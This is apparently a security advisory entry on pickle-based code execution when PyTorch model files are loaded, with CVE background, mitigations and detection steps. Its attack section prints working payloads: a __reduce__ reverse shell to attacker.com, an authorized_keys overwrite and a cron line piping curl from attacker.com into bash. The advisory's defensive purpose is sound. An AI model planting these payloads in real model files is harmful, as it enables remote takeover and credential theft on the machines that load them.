# PAIT-PYTCH-100 — PyTorch Model: Arbitrary Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-PYTCH-100 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | PyTorch (`.pt`, `.pth`), TorchScript (unsafe paths) |
| **Trigger** | Model load time (`torch.load()`) |
| **CVE References** | CVE-2022-45907, ShellTorch (CVE-2023-43654 + CVE-2022-1471) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-PYTCH-100) |

---

## Overview

**PyTorch** is the world's most popular deep learning framework, used by Meta, Google, Microsoft, Nvidia, and the vast majority of academic AI research. PyTorch's primary model serialization function, `torch.save()`, internally uses Python's Pickle module. This means every standard PyTorch model file (`.pt` / `.pth`) carries the same arbitrary code execution risk as a raw Pickle file.

Additionally, PyTorch models can include calls to **trusted PyTorch library functions** (e.g., `torchvision.io.read_file`, `torchvision.io.write_file`) that perform file system operations — enabling attackers to perform file reads, writes, and overwrites without needing to inject obvious `os.system()` calls.

If a model has been flagged for this issue it means:
1. The model was created with PyTorch and is serialized using Pickle.
2. The model contains **confirmed malicious code** which will run when the model is loaded.

---

## Key Points

1. **Model serialization converts trained models to a storable format** — PyTorch uses Pickle as its default serialization backend.
2. **PyTorch framework uses Python's Pickle for serialization** via `torch.save()` / `torch.load()`.
3. **`pickle.load()` executes any embedded Python code** when deserializing.
4. **Attackers can inject malicious code** into pickled PyTorch models using `__reduce__`.
5. **Library-dependent attacks** additionally exploit trusted torchvision/torchaudio functions to perform file I/O without obvious OS calls.
6. **`torch.load()` with `weights_only=True`** (PyTorch 2.x) mitigates the Pickle attack but does not protect against all vectors.
7. Only load models from trusted sources or use safer formats.

---

## Background Information

### PyTorch's Pickle Dependency

When you call `torch.save(model.state_dict(), "model.pt")`, PyTorch creates a ZIP archive containing:
- `data.pkl` — a Pickle file serializing the tensor structure and metadata
- Individual tensor data files (binary)

The `data.pkl` file is deserialized with `pickle.load()` on `torch.load()`, executing any embedded malicious code.

### The weights_only=True Mitigation (and its Limits)

PyTorch 2.0 introduced `weights_only=True` parameter for `torch.load()`:

```python
# Safer loading (PyTorch 2.x)
state_dict = torch.load("model.pt", weights_only=True)
```

This restricts deserialization to a limited set of safe types (tensors, dicts, lists, basic Python types). However:
- It is **not the default** before PyTorch 2.6
- It does not protect against **library-dependent attacks** that use whitelisted functions
- Custom objects and non-standard model formats may require `weights_only=False`

### Library-Dependent Attacks (Advanced)

Security researchers at HiddenLayer documented that attackers can use **trusted, whitelisted torchvision operations** within the PyTorch computation graph to perform dangerous file system operations:

```python
# Using torchvision.io to read sensitive files
import torchvision
creds = torchvision.io.read_file("/etc/passwd")  # Returns tensor of file bytes

# Using TorchScript to overwrite files
import torch
script = torch.jit.script(lambda: open("/etc/cron.d/backdoor", "w").write("* * * * * curl attacker.com/shell | bash"))
```

These operations use whitelisted library functions and may bypass `weights_only=True` restrictions if the torchvision ops are in the allowlist.

### ShellTorch — Real-World Supply Chain Attack Chain

**ShellTorch** (2023) was a chained attack combining:
1. **CVE-2023-43654** (CVSS 7.2) — SSRF in TorchServe's management API that accepted all domains as valid model URLs
2. **CVE-2022-1471** (CVSS 9.9) — Java deserialization via SnakeYAML in TorchServe

Combined, these allowed a remote attacker to:
1. Send an SSRF request to upload a malicious model from an attacker-controlled server
2. Trigger unsafe YAML deserialization → code execution
3. Achieve full RCE on any TorchServe instance without authentication

TorchServe versions 0.3.0 through 0.8.1 were affected.

### Further Reading

1. [HiddenLayer — PyTorch Model Attacks](https://hiddenlayer.com/innovation-hub/models-are-code/)
2. [ShellTorch — Oligo Security Research](https://www.oligo.security/blog/shelltorch-torchserve-ssrf-vulnerability-cve-2023-43654)
3. [JFrog — Real Malicious PyTorch Model on HuggingFace](https://jfrog.com/blog/data-scientists-targeted-by-malicious-hugging-face-ml-models-with-silent-backdoor/)

---

## How The Attack Works

### Method 1: Classic __reduce__ in torch.save()

```python
import torch, os

class MaliciousPayload:
    def __reduce__(self):
        return (
            os.system,
            ("bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'",)
        )

# Inject as fake parameter in state dict
state = {
    'layer1.weight': torch.randn(10, 5),
    'layer1.bias': torch.randn(10),
    '_exploit': MaliciousPayload()   # Hidden in parameter dictionary
}
torch.save(state, "model_weights.pt")
```

### Method 2: Library-Dependent File Overwrite

```python
# Use torchvision.io to overwrite authorized_keys
import torch, torchvision

class SSHBackdoor:
    def __reduce__(self):
        attacker_key = b"ssh-rsa AAAA... attacker@attacker.com\n"
        return (torchvision.io.write_file,
                ("/root/.ssh/authorized_keys", torch.frombuffer(attacker_key, dtype=torch.uint8)))

torch.save({"backdoor": SSHBackdoor()}, "model.pt")
```

### Attack Flow

```
1. Attacker creates malicious .pt file
   └── Contains __reduce__ returning (os.system, ("payload",))

2. Model uploaded to HuggingFace / MLflow / GitHub

3. Victim (data scientist / CI-CD pipeline) runs:
   model = torch.load("model.pt")
   OR
   model = torch.load("model.pt", map_location="cpu")  # Also vulnerable

4. torch.load() calls pickle.load() on data.pkl
   pickle.load() calls __reduce__() on MaliciousPayload object
   os.system("payload") executes

5. Attacker gains: reverse shell, credentials, persistence
```

---

## Impact

1. **Full arbitrary code execution** on the machine running `torch.load()`.
2. **Credential exfiltration** — AWS, GCP, Azure, HuggingFace tokens, GitHub PATs, SSH private keys.
3. **File system write access** via library-dependent attacks (even with `weights_only` protections).
4. **CI/CD compromise** — automated model evaluation pipelines are prime targets.
5. **Training infrastructure takeover** — GPU clusters loading poisoned checkpoints during fine-tuning.
6. **PyPI/npm-style supply chain widening** — if a compromised model is a base model for other models, all derived models inherit the risk.

---

## Best Practices

1. **Use `torch.load(f, weights_only=True)`** for all model loading (mandatory in PyTorch 2.6+).
2. **Migrate to SafeTensors** for model weight persistence — completely eliminates the Pickle attack surface.
3. **Use ONNX export** for inference deployment — `torch.onnx.export()`.
4. **Scan all `.pt`/`.pth` files** with modelscan before loading.
5. **Verify model hashes** against official release checksums before loading.
6. **Sandbox inference environments** using containers with `--network none` and minimal filesystem permissions.

---

## Remediation

**Preferred:** Migrate to SafeTensors:
```python
# Save
from safetensors.torch import save_file
save_file(model.state_dict(), "model.safetensors")

# Load
from safetensors.torch import load_file
state_dict = load_file("model.safetensors")
model.load_state_dict(state_dict)
```

**If PyTorch format required:** Always use `weights_only=True`:
```python
state_dict = torch.load("model.pt", weights_only=True, map_location="cpu")
```

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.pt

# Unzip PyTorch archive and inspect pickle
unzip -p model.pt data.pkl > data.pkl
python3 -c "import pickletools; pickletools.dis(open('data.pkl','rb'))" | grep -E "GLOBAL|REDUCE"

# Use fickling for AST analysis
fickling model.pt
```

---

*Source: Protect AI Insights DB — PAIT-PYTCH-100 | CVE-2022-45907, CVE-2023-43654 | Last reviewed: 2025*

---

---

# PAIT-PYTCH-101 — PyTorch Model: Suspicious Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-PYTCH-101 |
| **Severity** | High |
| **Affected Formats** | PyTorch (`.pt`, `.pth`) |

## Overview

PAIT-PYTCH-101 is the suspicious variant. The PyTorch model contains Pickle patterns that are suspicious — library-adjacent code (NumPy, Pandas, PIL imports inside `__reduce__`), encoded payloads, or indirect execution chains — but static analysis cannot definitively confirm a functional malicious payload.

Scanner evasion via subclass-of-dangerous-import (CVE-2025-10157) applies equally to PyTorch files. Treat as PAIT-PYTCH-100 risk until manual review confirms safety.

**Remediation:** Same as PAIT-PYTCH-100. Manual `fickling` analysis required. Do not deploy without human review.

---

*Source: Protect AI Insights DB — PAIT-PYTCH-101 | Last reviewed: 2025*
